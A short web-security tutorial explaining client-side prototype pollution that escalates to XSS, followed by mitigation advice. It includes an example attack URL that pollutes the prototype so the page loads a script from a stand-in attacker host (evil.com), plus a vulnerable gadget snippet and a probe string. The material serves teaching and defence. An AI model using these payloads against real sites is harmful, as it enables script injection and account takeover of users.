# Client-Side Prototype Pollution (XSS)

Prototype Pollution doesn't just happen on backend Node.js servers; it happens constantly in the user's web browser, leading to devastating Cross-Site Scripting (XSS) attacks.

**The Flaw (Vulnerable Libraries):**
Many popular frontend libraries (like older versions of jQuery or lodash) had vulnerable merge functions. If the website parses the URL query string and blindly merges it using one of these libraries, the browser's prototype gets polluted.

**The Exploit:**
1. The hacker sends a link to the victim: `https://bank.com/?__proto__[scriptUrl]=https://evil.com/malware.js`
2. The vulnerable frontend code parses the URL and pollutes the global prototype: `Object.prototype.scriptUrl = "https://evil.com/malware.js"`.
3. Later on the page, the application uses a secure "Gadget". A gadget is legitimate code that does something dangerous based on a configuration object.
   ```javascript
   let config = {};
   // The developer assumes config is empty. But it inherits the polluted prototype!
   let scriptElement = document.createElement("script");
   scriptElement.src = config.scriptUrl; 
   document.body.appendChild(scriptElement);
   ```
4. The application accidentally creates a script tag pointing to the hacker's malware, resulting in full XSS and account takeover.

**Where to Look (Golden Points):**
*   **The URL Hash:** Client-side pollution is often delivered via URL parameters or the URL fragment (the part after the `#`). Modern bug bounty hunters use automated browser extensions to inject `__proto__[test]=1` into every URL and check the browser console to see if the prototype was polluted.

<br>

# Prevention / Mitigation
*   **Object.create(null):** When creating dictionaries or maps in JavaScript that will hold user data, use `Object.create(null)` instead of `{}`. This creates an object with no prototype, rendering it immune to pollution.
*   **Freeze the Prototype:** Use `Object.freeze(Object.prototype)` early in the application's lifecycle to completely lock down the global prototype object, preventing any properties from being added or modified.
*   **Use Safe Merge Functions:** Never write custom recursive merge functions. Use established, actively maintained libraries (like `lodash`) and ensure they are updated to versions patched against prototype pollution.
